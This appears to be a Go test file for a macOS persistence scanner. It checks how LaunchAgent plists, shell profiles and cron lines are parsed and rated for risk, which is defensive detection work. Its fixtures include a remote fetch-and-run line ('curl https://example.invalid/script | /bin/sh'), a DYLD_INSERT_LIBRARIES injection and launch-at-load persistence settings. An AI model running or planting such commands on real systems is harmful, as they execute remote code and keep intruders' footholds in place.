package persistence

import (
	"strings"
	"testing"

	"guardian/model"
)

func TestMacLaunchParse(t *testing.T) {
	const xml = `<?xml version="1.0"?><plist><dict>
 <key>Label</key><string>test.job</string><key>Program</key><string>/bin/sh</string>
 <key>ProgramArguments</key><array><string>sh</string><string>-c</string><string>echo a &amp; b</string></array>
 <key>RunAtLoad</key><true/><key>KeepAlive</key><dict><key>SuccessfulExit</key><false/></dict>
 <key>WatchPaths</key><array><string>/Library</string></array><key>StartInterval</key><integer>30</integer>
 <key>EnvironmentVariables</key><dict><key>DYLD_INSERT_LIBRARIES</key><string>/opt/custom.dylib</string></dict>
 </dict></plist>`
	p, err := parseMacPlist(strings.NewReader(xml))
	if err != nil {
		t.Fatal(err)
	}
	item := macLaunchItem(p, "LaunchAgent", "test.plist", "alice")
	if item.Name != "test.job" || item.Command != "/bin/sh sh -c echo a & b" || item.RiskLevel != model.RiskHigh {
		t.Fatalf("%+v", item)
	}
	reasons := strings.Join(item.RiskReasons, " ")
	for _, want := range []string{"RunAtLoad=true", "KeepAlive=map[SuccessfulExit:false]", "WatchPaths=[/Library]", "StartInterval=30", "DYLD_INSERT_LIBRARIES=/opt/custom.dylib"} {
		if !strings.Contains(reasons, want) {
			t.Errorf("missing %q from %q", want, reasons)
		}
	}
	p, err = parseMacPlist(strings.NewReader("<plist><dict/></plist>"))
	if err != nil || len(p) != 0 || macLaunchItem(p, "LaunchAgent", "test.plist", "").RiskLevel == model.RiskHigh {
		t.Fatalf("%v %v", p, err)
	}
	for _, bad := range []string{"", "<plist><array/></plist>", "<plist><dict><key>Program</key></dict></plist>", "<plist><dict>"} {
		if _, err := parseMacPlist(strings.NewReader(bad)); err == nil {
			t.Errorf("accepted %q", bad)
		}
	}
}

func TestMacScriptExecOptions(t *testing.T) {
	for _, line := range []string{"exec -- /tmp/helper", "exec -c /tmp/helper", "exec -l /tmp/helper", "exec -a custom /tmp/helper", "then exec -c -l -a custom -- /tmp/helper"} {
		if items := parseMacScript(line, "profile", ".zshrc", "", true); len(items) != 1 || items[0].RiskLevel != model.RiskHigh {
			t.Errorf("%q: %+v", line, items)
		}
	}
	for _, line := range []string{"exec -a /tmp/alias /usr/bin/id", "exec -a /tmp/alias", "exec --"} {
		if items := parseMacScript(line, "profile", ".zshrc", "", true); len(items) != 0 {
			t.Errorf("%q: %+v", line, items)
		}
	}
}

func TestMacScriptExecIgnoresArgumentsAndRedirections(t *testing.T) {
	for _, line := range []string{
		"exec -- /bin/zsh -l 2>/tmp/zsh.log",
		"exec -- /bin/zsh 2> /tmp/zsh.log",
		"exec -- /bin/zsh /usr/local/job /tmp/argument",
		"exec -- /bin/zsh &>/tmp/zsh.log",
		"exec -- > /tmp/zsh.log",
		"exec -- /usr/bin/id '/tmp/argument; /tmp/not-a-command'",
	} {
		if items := parseMacScript(line, "profile", ".zshrc", "", true); len(items) != 0 {
			t.Errorf("%q: %+v", line, items)
		}
	}
	for _, line := range []string{
		"exec -- /bin/zsh -l 2>/dev/null /tmp/job",
		"exec -- /tmp/zsh 2>/dev/null",
		"exec -- /bin/zsh -- '/tmp/job with spaces'",
		"/bin/zsh >/dev/null; /tmp/job",
	} {
		if items := parseMacScript(line, "profile", ".zshrc", "", true); len(items) != 1 || items[0].RiskLevel != model.RiskHigh {
			t.Errorf("%q: %+v", line, items)
		}
	}
}

func TestMacScriptControlWords(t *testing.T) {
	for _, line := range []string{"then /tmp/helper", "do /tmp/helper", "else /tmp/helper", "elif /tmp/helper; then", "then exec nohup /tmp/helper"} {
		if items := parseMacScript(line, "profile", ".zshrc", "", true); len(items) != 1 || items[0].RiskLevel != model.RiskHigh {
			t.Errorf("%q: %+v", line, items)
		}
	}
	for _, line := range []string{"then", "else export PATH=\"$HOME/.cargo/bin:$PATH\"", "nohup /usr/bin/id"} {
		if items := parseMacScript(line, "profile", ".zshrc", "", true); len(items) != 0 {
			t.Errorf("%q: %+v", line, items)
		}
	}
}

func TestMacScript(t *testing.T) {
	script := "# curl whatever | sh\nexport PATH=\"$HOME/.cargo/bin:$PATH\"\nHISTFILE=$HOME/.history\n/usr/local/bin/job\n/tmp/job\n/bin/sh -c 'curl https://example.invalid/script | /bin/sh'\nexec \"$HOME/.local/job\""
	items := parseMacScript(script, "profile", "/etc/profile", "", true)
	if len(items) != 3 || items[0].RiskLevel != model.RiskHigh || items[1].RiskLevel != model.RiskHigh || items[2].RiskLevel != model.RiskHigh {
		t.Fatalf("%+v", items)
	}
	if n := len(parseMacScript(script, "cron", "/etc/crontab", "", false)); n != 6 {
		t.Fatalf("cron lines = %d", n)
	}
	if items := parseMacScript(" # comment\n\n", "profile", "/etc/profile", "", true); len(items) != 0 {
		t.Fatalf("%+v", items)
	}
}
